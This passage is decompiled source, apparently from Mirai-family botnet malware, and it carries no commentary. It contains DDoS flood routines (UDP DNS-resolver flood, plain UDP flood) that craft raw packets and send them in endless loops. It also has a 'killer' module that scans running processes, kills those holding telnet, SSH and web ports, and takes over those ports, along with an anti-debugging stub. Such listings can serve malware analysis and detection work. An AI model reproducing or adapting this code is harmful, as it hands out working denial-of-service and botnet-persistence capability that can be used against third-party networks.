          *(uint16_t *)(puVar9 + 0x16) = uVar4;
          uVar4 = htons((short)local_2c[0] + 0xc);
          *(uint16_t *)(puVar9 + 0x18) = uVar4;
          *(undefined4 *)(puVar9 + 0x1c) = 0xffffffff;
          util_memcpy(puVar9 + 0x20,uVar7,local_2c[0]);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      }
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar12 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar6 + local_30 * 4);
          if (*(byte *)(iVar12 + 0x14) < 0x20) {
            uVar10 = ntohl(*(uint32_t *)(iVar12 + 0x10));
            uVar11 = rand_next();
            uVar10 = htonl(uVar10 + (uVar11 >> *(sbyte *)(local_30 * 0x18 + param_2 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar10;
          }
          if (__hostshort == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar5;
          }
          if (__hostshort_00 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar5;
          }
          if (__hostshort_01 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar5;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar5 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar5;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar5 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_2c[0] + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar5;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_2c[0] + 0x20,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udpdns @ 00014650 ----

void attack_method_udpdns(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  short sVar1;
  char cVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  byte bVar6;
  uint16_t __hostshort;
  uint16_t __hostshort_00;
  uint16_t __hostshort_01;
  uint16_t __hostshort_02;
  uint16_t uVar7;
  undefined2 uVar8;
  void *pvVar9;
  int iVar10;
  undefined4 uVar11;
  int __fd;
  int iVar12;
  undefined1 *puVar13;
  char cVar14;
  int iVar15;
  char *pcVar16;
  sockaddr *__addr;
  char *pcVar17;
  void *__buf;
  char *pcVar18;
  char *pcVar19;
  uint uVar20;
  undefined4 *puVar21;
  int local_34;
  int local_2c [2];
  
  pvVar9 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,0xffff);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0x35);
  __hostshort_02 = attack_get_opt_int(param_3,param_4,9,0xffff);
  bVar6 = attack_get_opt_int(param_3,param_4,0,0xc);
  iVar10 = attack_get_opt_str(param_3,param_4,8,0);
  uVar11 = get_dns_resolver();
  iVar15 = DAT_00014b3c + 0x14764;
  if (iVar10 != 0) {
    local_34 = util_strlen(iVar10);
    __fd = socket(2,3,0x11);
    if (__fd != -1) {
      local_2c[0] = 1;
      iVar12 = setsockopt(__fd,0,3,local_2c,4);
      if (iVar12 != -1) {
        local_2c[0] = 0;
        uVar20 = (uint)bVar6;
        if (param_1 != 0) {
          puVar21 = *(undefined4 **)(iVar15 + DAT_00014b40);
          sVar1 = (short)local_34 + (ushort)bVar6;
          do {
            iVar15 = local_2c[0];
            puVar13 = (undefined1 *)calloc(600,1);
            *(undefined1 **)((int)pvVar9 + iVar15 * 4) = puVar13;
            puVar13[1] = uVar3;
            *puVar13 = 0x45;
            uVar7 = htons(sVar1 + 0x2f);
            *(uint16_t *)(puVar13 + 2) = uVar7;
            uVar7 = htons(__hostshort);
            *(uint16_t *)(puVar13 + 4) = uVar7;
            puVar13[8] = uVar4;
            if (cVar5 != '\0') {
              uVar7 = htons(0x4000);
              *(uint16_t *)(puVar13 + 6) = uVar7;
            }
            *(undefined4 *)(puVar13 + 0x10) = uVar11;
            *(undefined4 *)(puVar13 + 0xc) = *puVar21;
            puVar13[9] = 0x11;
            uVar7 = htons(__hostshort_00);
            *(uint16_t *)(puVar13 + 0x14) = uVar7;
            uVar7 = htons(__hostshort_01);
            *(uint16_t *)(puVar13 + 0x16) = uVar7;
            uVar7 = htons(sVar1 + 0x1b);
            *(uint16_t *)(puVar13 + 0x18) = uVar7;
            uVar7 = htons(__hostshort_02);
            *(uint16_t *)(puVar13 + 0x1c) = uVar7;
            uVar7 = htons(0x100);
            *(uint16_t *)(puVar13 + 0x1e) = uVar7;
            uVar7 = htons(1);
            puVar13[0x28] = bVar6;
            *(uint16_t *)(puVar13 + 0x20) = uVar7;
            pcVar17 = puVar13 + uVar20 + 0x29;
            pcVar18 = pcVar17 + 1;
            util_memcpy(pcVar18,iVar10,local_34 + 1);
            pcVar19 = pcVar17;
            if (local_34 < 1) {
              cVar14 = '\0';
            }
            else {
              cVar14 = '\0';
              pcVar16 = (char *)(iVar10 + -1);
              do {
                pcVar16 = pcVar16 + 1;
                cVar2 = cVar14 + '\x01';
                if (*pcVar16 == '.') {
                  *pcVar19 = cVar14;
                  cVar2 = '\0';
                  pcVar19 = pcVar18;
                }
                cVar14 = cVar2;
                pcVar18 = pcVar18 + 1;
              } while (pcVar16 != (char *)(iVar10 + -1) + local_34);
            }
            *pcVar19 = cVar14;
            uVar7 = htons(1);
            *(uint16_t *)(pcVar17 + local_34 + 2) = uVar7;
            uVar7 = htons(1);
            local_2c[0] = local_2c[0] + 1;
            *(uint16_t *)(pcVar17 + local_34 + 4) = uVar7;
          } while (local_2c[0] < (int)param_1);
        }
        local_34 = local_34 + uVar20;
        do {
          do {
            local_2c[0] = 0;
          } while (param_1 == 0);
          do {
            __buf = *(void **)((int)pvVar9 + local_2c[0] * 4);
            if (__hostshort == 0xffff) {
              uVar8 = rand_next();
              *(undefined2 *)((int)__buf + 4) = uVar8;
            }
            if (__hostshort_00 == 0xffff) {
              uVar8 = rand_next();
              *(undefined2 *)((int)__buf + 0x14) = uVar8;
            }
            if (__hostshort_01 == 0xffff) {
              uVar8 = rand_next();
              *(undefined2 *)((int)__buf + 0x16) = uVar8;
            }
            if (__hostshort_02 == 0xffff) {
              uVar8 = rand_next();
              *(undefined2 *)((int)__buf + 0x1c) = uVar8;
            }
            rand_alpha_str((int)__buf + 0x29,uVar20);
            *(undefined2 *)((int)__buf + 10) = 0;
            uVar8 = checksum_generic(__buf,0x14);
            *(undefined2 *)((int)__buf + 10) = uVar8;
            *(undefined2 *)((int)__buf + 0x1a) = 0;
            uVar8 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                    local_34 + 0x1b);
            *(undefined2 *)((int)__buf + 0x1a) = uVar8;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined4 *)(__addr->sa_data + 2) = uVar11;
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
            sendto(__fd,__buf,local_34 + 0x2f,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while( true );
      }
      close(__fd);
    }
  }
  return;
}

// ---- attack_method_udpplain @ 00014b44 ----

void attack_method_udpplain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  uint16_t __hostshort;
  uint16_t uVar2;
  void *pvVar3;
  void *pvVar4;
  uint uVar5;
  void *pvVar6;
  int __fd;
  uint32_t uVar7;
  uint uVar8;
  int *piVar9;
  size_t sVar10;
  undefined4 *puVar11;
  undefined4 *local_50;
  uint16_t local_48;
  sockaddr local_38;
  
  pvVar3 = calloc(param_1,4);
  pvVar4 = calloc(param_1,4);
  __hostshort = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar1 = attack_get_opt_int(param_3,param_4,1);
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  if (uVar2 == 0xffff) {
    local_48 = rand_next();
  }
  else {
    local_48 = htons(uVar2);
  }
  if (param_1 != 0) {
    piVar9 = (int *)((int)pvVar4 + -4);
    puVar11 = (undefined4 *)((int)pvVar3 + -4);
    sVar10 = 0;
    do {
      while( true ) {
        pvVar6 = calloc(0xffff,1);
        puVar11 = puVar11 + 1;
        *puVar11 = pvVar6;
        if (__hostshort == 0xffff) {
          uVar2 = rand_next();
        }
        else {
          uVar2 = htons(__hostshort);
        }
        *(uint16_t *)param_2->sa_data = uVar2;
        __fd = socket(2,2,0x11);
        piVar9 = piVar9 + 1;
        *piVar9 = __fd;
        if (__fd == -1) {
          return;
        }
        local_38.sa_data._0_2_ = local_48;
        local_38.sa_family = 2;
        local_38.sa_data[2] = '\0';
        local_38.sa_data[3] = '\0';
        local_38.sa_data[4] = '\0';
        local_38.sa_data[5] = '\0';
        bind(__fd,&local_38,0x10);
        if ((byte)param_2[1].sa_data[2] < 0x20) break;
        sVar10 = sVar10 + 1;
        connect(__fd,param_2,0x10);
        param_2 = (sockaddr *)(param_2[1].sa_data + 6);
        if (sVar10 == param_1) goto LAB_00014ccc;
      }
      uVar7._0_2_ = param_2[1].sa_family;
      uVar7._2_1_ = param_2[1].sa_data[0];
      uVar7._3_1_ = param_2[1].sa_data[1];
      sVar10 = sVar10 + 1;
      uVar7 = ntohl(uVar7);
      uVar8 = rand_next();
      uVar7 = htonl(uVar7 + (uVar8 >> param_2[1].sa_data[2]));
      *(uint32_t *)(param_2->sa_data + 2) = uVar7;
      connect(__fd,param_2,0x10);
      param_2 = (sockaddr *)(param_2[1].sa_data + 6);
    } while (sVar10 != param_1);
  }
LAB_00014ccc:
  local_50 = (undefined4 *)((int)pvVar3 + -4);
  uVar5 = uVar5 & 0xffff;
  while (param_1 != 0) {
    while (cVar1 == '\0') {
      sVar10 = 0;
      piVar9 = (int *)((int)pvVar4 + -4);
      puVar11 = local_50;
      do {
        puVar11 = puVar11 + 1;
        piVar9 = piVar9 + 1;
        sVar10 = sVar10 + 1;
        send(*piVar9,(void *)*puVar11,uVar5,0x4000);
      } while (sVar10 != param_1);
      if (param_1 == 0) goto LAB_00014d18;
    }
    sVar10 = 0;
    piVar9 = (int *)((int)pvVar4 + -4);
    puVar11 = local_50;
    do {
      puVar11 = puVar11 + 1;
      pvVar3 = (void *)*puVar11;
      sVar10 = sVar10 + 1;
      rand_str(pvVar3,uVar5);
      piVar9 = piVar9 + 1;
      send(*piVar9,pvVar3,uVar5,0x4000);
    } while (sVar10 != param_1);
  }
LAB_00014d18:
  do {
  } while( true );
}

// ---- checksum_generic @ 00014ddc ----

uint checksum_generic(ushort *param_1,uint param_2)

{
  ushort *puVar1;
  ushort *puVar2;
  uint uVar3;
  
  if (param_2 < 2) {
    uVar3 = 0;
  }
  else {
    uVar3 = 0;
    puVar2 = (ushort *)((int)param_1 + (param_2 - 2 & 0xfffffffe) + 2);
    do {
      puVar1 = param_1 + 1;
      uVar3 = uVar3 + *param_1;
      param_1 = puVar1;
    } while (puVar1 != puVar2);
    param_2 = param_2 & 1;
    param_1 = puVar2;
  }
  if (param_2 == 1) {
    uVar3 = uVar3 + (byte)*param_1;
  }
  uVar3 = (uVar3 & 0xffff) + (uVar3 >> 0x10);
  return ~(uVar3 + (uVar3 >> 0x10)) & 0xffff;
}

// ---- checksum_tcpudp @ 00014e3c ----

uint checksum_tcpudp(int param_1,ushort *param_2,int param_3,uint param_4)

{
  uint uVar1;
  uint16_t uVar2;
  ushort *puVar3;
  uint uVar5;
  int iVar6;
  uint uVar7;
  bool bVar8;
  ushort *puVar4;
  
  uVar7 = *(uint *)(param_1 + 0x10);
  uVar5 = *(uint *)(param_1 + 0xc);
  if ((int)param_4 < 2) {
    iVar6 = 0;
  }
  else {
    iVar6 = 0;
    uVar1 = param_4 - 2 >> 1;
    puVar3 = param_2;
    do {
      puVar4 = puVar3 + 1;
      iVar6 = iVar6 + (uint)*puVar3;
      puVar3 = puVar4;
    } while (param_2 + uVar1 + 1 != puVar4);
    param_4 = (param_4 - 2) + uVar1 * -2;
    param_2 = param_2 + uVar1 + 1;
  }
  bVar8 = param_4 == 1;
  if (bVar8) {
    param_4 = (uint)(byte)*param_2;
  }
  if (bVar8) {
    iVar6 = iVar6 + param_4;
  }
  uVar2 = htons((ushort)*(byte *)(param_1 + 9));
  for (uVar5 = (uint)uVar2 +
               param_3 + (uVar5 & 0xffff) + (uVar5 >> 0x10) + (uVar7 >> 0x10) + (uVar7 & 0xffff) +
               iVar6; uVar5 >> 0x10 != 0; uVar5 = (uVar5 >> 0x10) + (uVar5 & 0xffff)) {
  }
  return ~uVar5 & 0xffff;
}

// ---- killer_kill_by_port @ 00014ed8 ----

int killer_kill_by_port(uint16_t param_1)

{
  byte bVar1;
  bool bVar2;
  bool bVar3;
  uint16_t uVar4;
  int iVar5;
  char *pcVar6;
  int iVar7;
  undefined4 uVar8;
  DIR *__dirp;
  dirent64 *pdVar9;
  ssize_t sVar10;
  DIR *__dirp_00;
  __pid_t __pid;
  bool bVar11;
  int iVar12;
  uint uVar13;
  byte *pbVar14;
  int iVar15;
  undefined4 *local_2254;
  undefined4 local_224c;
  undefined4 local_2248;
  undefined4 local_2244;
  undefined4 local_2240;
  undefined2 local_223c;
  undefined2 local_223a;
  undefined1 local_2238;
  undefined4 local_222c;
  undefined1 local_2228 [512];
  char acStack_2028 [4096];
  char acStack_1028 [4100];
  
  acStack_2028[0] = '\0';
  acStack_2028[1] = '\0';
  acStack_2028[2] = '\0';
  acStack_2028[3] = '\0';
  memset(acStack_2028 + 4,0,0xffc);
  acStack_1028[0] = '\0';
  acStack_1028[1] = '\0';
  acStack_1028[2] = '\0';
  acStack_1028[3] = '\0';
  memset(acStack_1028 + 4,0,0xffc);
  local_222c = 0;
  memset(local_2228,0,0x1fd);
  local_224c = 0;
  local_2248 = 0;
  local_2244 = 0;
  local_2240 = 0;
  uVar4 = ntohs(param_1);
  util_itoa(uVar4,0x10,&local_223c);
  iVar5 = util_strlen(&local_223c);
  if (iVar5 == 2) {
    local_2238 = 0;
    local_223a = local_223c;
    local_223c = 0x3030;
  }
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  table_unlock_val(0xf);
  table_unlock_val(0x11);
  pcVar6 = (char *)table_retrieve_val(0x11,0);
  iVar5 = open(pcVar6,0);
  if (iVar5 == -1) {
    return 0;
  }
LAB_00014fcc:
  do {
    do {
      do {
        do {
          iVar7 = util_fdgets(&local_222c,0x200,iVar5);
          if (iVar7 == 0) goto LAB_00015128;
          uVar13 = local_222c & 0xff;
          if (uVar13 == 0 || uVar13 == 0x3a) {
            iVar7 = 0;
          }
          else {
            iVar7 = 0;
            pbVar14 = (byte *)((int)&local_222c + 1);
            do {
              uVar13 = (uint)*pbVar14;
              iVar7 = iVar7 + 1;
              pbVar14 = pbVar14 + 1;
            } while (uVar13 != 0 && uVar13 != 0x3a);
          }
        } while (uVar13 == 0);
        iVar12 = iVar7 + 2;
        iVar15 = iVar12;
        if ((local_2228[iVar7 + -2] & 0xdf) != 0) {
          pbVar14 = (byte *)((int)&local_222c + iVar12);
          do {
            pbVar14 = pbVar14 + 1;
            iVar15 = iVar15 + 1;
          } while ((*pbVar14 & 0xdf) != 0);
        }
        iVar12 = (int)&local_222c + iVar12;
        local_2228[iVar15 + -4] = 0;
        uVar8 = util_strlen(iVar12);
        iVar7 = util_stristr(iVar12,uVar8,&local_223c);
      } while (iVar7 == -1);
      iVar7 = iVar15 + 1;
      bVar11 = false;
      pbVar14 = (byte *)((int)&local_222c + iVar15 + 2);
      bVar2 = false;
      iVar15 = 0;
      do {
        bVar1 = *pbVar14;
        while( true ) {
          iVar7 = iVar7 + 1;
          iVar12 = iVar7;
          if (bVar1 == 0) {
            if (bVar11) goto LAB_000150f4;
            goto LAB_00014fcc;
          }
          pbVar14 = pbVar14 + 1;
          if (bVar1 == 9 || bVar1 == 0x20) break;
          bVar3 = false;
          if ((!bVar2) || (iVar15 = iVar15 + 1, bVar2 = bVar3, iVar15 != 1)) goto LAB_000150c4;
          bVar1 = *pbVar14;
          if (*pbVar14 == 0x41) {
            bVar11 = true;
          }
        }
        bVar2 = true;
LAB_000150c4:
      } while (iVar15 != 7);
    } while (!bVar11);
    if ((bVar1 & 0xdf) != 0) {
      pbVar14 = (byte *)((int)&local_222c + iVar7);
      do {
        pbVar14 = pbVar14 + 1;
        iVar12 = iVar12 + 1;
      } while ((*pbVar14 & 0xdf) != 0);
    }
LAB_000150f4:
    iVar7 = (int)&local_222c + iVar7;
    local_2228[iVar12 + -4] = 0;
    iVar15 = util_strlen(iVar7);
  } while (0xf < iVar15);
  util_strcpy(&local_224c,iVar7);
LAB_00015128:
  local_2254 = &local_224c;
  close(iVar5);
  iVar5 = util_strlen(local_2254);
  if (iVar5 == 0) {
    table_lock_val(0xd);
    table_lock_val(0xe);
    table_lock_val(0xf);
    table_lock_val(0x11);
    return 0;
  }
  pcVar6 = (char *)table_retrieve_val(0xd,0);
  __dirp = opendir(pcVar6);
  if (__dirp == (DIR *)0x0) {
    iVar5 = 0;
  }
  else {
    iVar5 = 0;
    iVar7 = DAT_00015448 + 0x15170;
    while (pdVar9 = readdir64(__dirp), pdVar9 != (dirent64 *)0x0) {
      if (iVar5 != 0) {
        iVar5 = 1;
        break;
      }
      if ((byte)pdVar9->d_name[0] - 0x30 < 10) {
        pcVar6 = pdVar9->d_name;
        uVar8 = table_retrieve_val(0xd,0);
        util_strcpy(acStack_2028,uVar8);
        iVar15 = util_strlen(acStack_2028);
        util_strcpy(acStack_2028 + iVar15,pcVar6);
        iVar15 = util_strlen(acStack_2028);
        uVar8 = table_retrieve_val(0xe,0);
        util_strcpy(acStack_2028 + iVar15,uVar8);
        sVar10 = readlink(acStack_2028,acStack_1028,0x1000);
        if (sVar10 != -1) {
          uVar8 = table_retrieve_val(0xd,0);
          util_strcpy(acStack_2028,uVar8);
          iVar15 = util_strlen(acStack_2028);
          util_strcpy(acStack_2028 + iVar15,pcVar6);
          iVar15 = util_strlen(acStack_2028);
          uVar8 = table_retrieve_val(0xf,0);
          util_strcpy(acStack_2028 + iVar15,uVar8);
          __dirp_00 = opendir(acStack_2028);
          if (__dirp_00 != (DIR *)0x0) {
            while ((pdVar9 = readdir64(__dirp_00), pdVar9 != (dirent64 *)0x0 && (iVar5 == 0))) {
              util_zero(acStack_1028,0x1000);
              uVar8 = table_retrieve_val(0xd,0);
              util_strcpy(acStack_2028,uVar8);
              iVar15 = util_strlen(acStack_2028);
              util_strcpy(acStack_2028 + iVar15,pcVar6);
              iVar15 = util_strlen(acStack_2028);
              uVar8 = table_retrieve_val(0xf,0);
              util_strcpy(acStack_2028 + iVar15,uVar8);
              iVar15 = util_strlen(acStack_2028);
              util_strcpy(acStack_2028 + iVar15,iVar7);
              iVar15 = util_strlen(acStack_2028);
              util_strcpy(acStack_2028 + iVar15,pdVar9->d_name);
              sVar10 = readlink(acStack_2028,acStack_1028,0x1000);
              if (sVar10 != -1) {
                uVar8 = util_strlen(acStack_1028);
                iVar15 = util_stristr(acStack_1028,uVar8,local_2254);
                if (iVar15 != -1) {
                  __pid = util_atoi(pcVar6,10);
                  iVar5 = 1;
                  kill(__pid,9);
                }
              }
            }
            closedir(__dirp_00);
          }
        }
      }
    }
    closedir(__dirp);
  }
  sleep(1);
  table_lock_val(0xd);
  table_lock_val(0xe);
  table_lock_val(0xf);
  return iVar5;
}

// ---- killer_init @ 0001544c ----

void killer_init(void)

{
  uint16_t uVar1;
  __pid_t _Var2;
  undefined1 *puVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  ssize_t sVar7;
  DIR *__dirp;
  dirent64 *pdVar8;
  int iVar9;
  int iVar10;
  char *pcVar11;
  int iVar12;
  char *pcVar13;
  int *piVar14;
  bool bVar15;
  undefined8 uVar16;
  int local_2128;
  uint local_2124;
  int local_2110;
  int local_210c;
  sockaddr sStack_2108;
  sockaddr sStack_20f8;
  sockaddr sStack_20e8;
  sockaddr sStack_20d8;
  sockaddr sStack_20c8;
  sockaddr sStack_20b8;
  char acStack_20a8 [64];
  undefined1 auStack_2068 [64];
  char acStack_2028 [4096];
  char acStack_1028 [4100];
  
  iVar12 = DAT_00015bcc + 0x15468;
  local_2124 = __time64(0);
  _Var2 = fork();
  **(__pid_t **)(iVar12 + DAT_00015bd0) = _Var2;
  if (_Var2 < 1 && _Var2 != -1) {
    sleep(5);
    puVar3 = (undefined1 *)malloc(0x1000);
    iVar5 = DAT_00015bd8;
    piVar14 = *(int **)(iVar12 + DAT_00015bd4);
    *puVar3 = 0;
    *piVar14 = (int)puVar3;
    *(undefined4 *)(iVar5 + 0x154dc) = 0;
    table_unlock_val(0xd);
    table_unlock_val(0xe);
    uVar4 = table_retrieve_val(0xd,0);
    iVar12 = util_strcpy(acStack_1028,uVar4);
    pcVar13 = acStack_1028 + iVar12;
    _Var2 = getpid();
    uVar4 = util_itoa(_Var2,10,acStack_2028);
    iVar12 = util_strcpy(pcVar13,uVar4);
    uVar4 = table_retrieve_val(0xe,0);
    iVar5 = util_strcpy(pcVar13 + iVar12,uVar4);
    iVar6 = open(acStack_1028,0);
    if (iVar6 != -1) {
      close(iVar6);
      table_lock_val(0xd);
      table_lock_val(0xe);
      sVar7 = readlink(acStack_1028,(char *)*piVar14,0xfff);
      if (sVar7 != -1) {
        *(undefined1 *)(*piVar14 + sVar7) = 0;
      }
      iVar6 = 400;
      local_2128 = 0;
      util_zero(acStack_1028,pcVar13 + iVar12 + (iVar5 - (int)acStack_1028));
      while( true ) {
        table_unlock_val(0xd);
        pcVar13 = (char *)table_retrieve_val(0xd,0);
        __dirp = opendir(pcVar13);
        if (__dirp == (DIR *)0x0) break;
        table_lock_val(0xd);
        uVar1 = htons(0xbbe5);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x7c7);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x53a);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x50);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x1bb);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x10e1);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x1a0b);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x1a29);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x16);
        killer_kill_by_port(uVar1);
        sStack_2108.sa_data._0_2_ = htons(0x16);
        sStack_20f8.sa_data._0_2_ = htons(0x17);
        sStack_20e8.sa_data._0_2_ = htons(0xd0a5);
        sStack_20d8.sa_data._0_2_ = htons(0x50);
        sStack_20b8.sa_data._0_2_ = htons(0x915f);
        sStack_20c8.sa_data._0_2_ = htons(0xce85);
        iVar12 = socket(2,1,0);
        if (iVar12 != -1) {
          bind(iVar12,&sStack_2108,0x10);
          listen(iVar12,1);
        }
        uVar1 = htons(0x17);
        iVar12 = killer_kill_by_port(uVar1);
        if (iVar12 == 0) {
          uVar1 = htons(0xd0a5);
          iVar12 = killer_kill_by_port(uVar1);
          if (iVar12 == 0) {
            uVar1 = htons(0x50);
            iVar12 = killer_kill_by_port(uVar1);
            if (iVar12 == 0) {
              uVar1 = htons(0xce85);
              iVar12 = killer_kill_by_port(uVar1);
              if (iVar12 == 0) {
                uVar1 = htons(0x915f);
                killer_kill_by_port(uVar1);
              }
            }
          }
        }
        iVar12 = socket(2,1,0);
        if (iVar12 != -1) {
          bind(iVar12,&sStack_20f8,0x10);
          listen(iVar12,1);
        }
        iVar12 = socket(2,1,0);
        if (iVar12 != -1) {
          bind(iVar12,&sStack_20e8,0x10);
          listen(iVar12,1);
        }
        iVar12 = socket(2,1,0);
        if (iVar12 != -1) {
          bind(iVar12,&sStack_20d8,0x10);
          listen(iVar12,1);
        }
        iVar12 = socket(2,1,0);
        if (iVar12 != -1) {
          bind(iVar12,&sStack_20c8,0x10);
          listen(iVar12,1);
        }
        iVar5 = socket(2,1,0);
        iVar12 = iVar6;
        if (iVar5 != -1) {
          bind(iVar5,&sStack_20b8,0x10);
          listen(iVar5,1);
        }
LAB_000157f8:
        pdVar8 = readdir64(__dirp);
        iVar6 = iVar12;
        if (pdVar8 != (dirent64 *)0x0) {
LAB_00015808:
          iVar12 = iVar6;
          if ((byte)pdVar8->d_name[0] - 0x30 < 10) {
            pcVar13 = pdVar8->d_name;
            local_2128 = local_2128 + 1;
            iVar12 = atoi(pcVar13);
            if (iVar12 <= iVar6) {
              uVar16 = __time64(0);
              iVar5 = (int)((ulonglong)uVar16 >> 0x20) -
                      (((int)local_2124 >> 0x1f) + (uint)((uint)uVar16 < local_2124));
              bVar15 = 600 < (uint)uVar16 - local_2124;
              if (0 < (int)(iVar5 + (uint)bVar15) == SBORROW4(-iVar5,(uint)bVar15)) {
                bVar15 = 400 < iVar12;
                iVar12 = iVar6;
                if ((bVar15) &&
                   (((uint)(local_2128 * -0x33333333) >> 1 | local_2128 * -0x80000000) < 0x1999999a)
                   ) goto LAB_00015a9c;
              }
              else {
                iVar12 = 400;
              }
              goto LAB_000157f8;
            }
            local_2124 = __time64(0);
            table_unlock_val(0xd);
            table_unlock_val(0xe);
            uVar4 = table_retrieve_val(0xd,0);
            iVar5 = util_strcpy(acStack_20a8,uVar4);
            pcVar11 = acStack_20a8 + iVar5;
            iVar5 = util_strcpy(pcVar11,pcVar13);
            uVar4 = table_retrieve_val(0xe,0);
            util_strcpy(pcVar11 + iVar5,uVar4);
            uVar4 = table_retrieve_val(0xd,0);
            iVar5 = util_strcpy(auStack_2068,uVar4);
            puVar3 = auStack_2068 + iVar5;
            iVar5 = util_strcpy(puVar3,pcVar13);
            uVar4 = table_retrieve_val(0x1e,0);
            util_strcpy(puVar3 + iVar5,uVar4);
            table_lock_val(0xd);
            table_lock_val(0xe);
            sVar7 = readlink(acStack_20a8,acStack_2028,0xfff);
            if (sVar7 != -1) {
              acStack_2028[sVar7] = '\0';
              table_unlock_val(0x1f);
              uVar4 = table_retrieve_val(0x1f,0);
              iVar5 = util_stristr(acStack_2028,sVar7 + -1,uVar4);
              if (iVar5 != -1) {
                unlink(acStack_2028);
                kill(iVar12,9);
              }
              table_lock_val(0x1f);
              _Var2 = getpid();
              if (((_Var2 == iVar12) || (_Var2 = getppid(), _Var2 == iVar12)) ||
                 (iVar5 = util_strcmp(acStack_2028,*piVar14), iVar5 != 0)) goto LAB_000157f8;
              iVar5 = open(acStack_2028,0);
              if (iVar5 == -1) {
                kill(iVar12,9);
              }
              close(iVar5);
            }
            iVar5 = open(acStack_20a8,0);
            if (iVar5 != -1) {
              table_unlock_val(0x12);
              table_unlock_val(0x13);
              iVar6 = table_retrieve_val(0x12,&local_2110);
              iVar9 = table_retrieve_val(0x13,&local_210c);
              while (sVar7 = read(iVar5,acStack_1028,0x1000), 0 < sVar7) {
                if (local_2110 <= sVar7) {
                  iVar10 = 0;
                  pcVar13 = acStack_1028;
                  do {
                    pcVar11 = pcVar13 + 1;
                    if (*pcVar13 == *(char *)(iVar6 + iVar10)) {
                      iVar10 = iVar10 + 1;
                      if (local_2110 == iVar10) goto LAB_00015a5c;
                    }
                    else {
                      iVar10 = 0;
                    }
                    pcVar13 = pcVar11;
                  } while (acStack_1028 + sVar7 != pcVar11);
                }
                if (local_210c <= sVar7) {
                  iVar10 = 0;
                  pcVar13 = acStack_1028;
                  do {
                    pcVar11 = pcVar13 + 1;
                    if (*pcVar13 == *(char *)(iVar9 + iVar10)) {
                      iVar10 = iVar10 + 1;
                      if (local_210c == iVar10) goto LAB_00015a5c;
                    }
                    else {
                      iVar10 = 0;
                    }
                    pcVar13 = pcVar11;
                  } while (acStack_1028 + sVar7 != pcVar11);
                }
              }
              table_lock_val(0x12);
              table_lock_val(0x13);
              close(iVar5);
            }
            goto LAB_00015a80;
          }
          goto LAB_000157f8;
        }
LAB_00015ab4:
        closedir(__dirp);
      }
    }
  }
  return;
LAB_00015a5c:
  table_lock_val(0x12);
  table_lock_val(0x13);
  close(iVar5);
  kill(iVar12,9);
LAB_00015a80:
  util_zero(acStack_20a8,0x40);
  util_zero(auStack_2068,0x40);
  iVar6 = iVar12;
LAB_00015a9c:
  sleep(1);
  pdVar8 = readdir64(__dirp);
  if (pdVar8 == (dirent64 *)0x0) goto LAB_00015ab4;
  goto LAB_00015808;
}

// ---- anti_gdb_entry @ 00015bdc ----

void anti_gdb_entry(void)

{
  *(int *)(DAT_00015bf4 + 0x15bec) = DAT_00015bf8 + 0x15bf0;
  return;
}

// ---- teardown_connection @ 00015bfc ----

void teardown_connection(void)

{
  if (*(int *)(DAT_00015c30 + 0x15c0c) != -1) {
    close(*(int *)(DAT_00015c30 + 0x15c0c));
  }
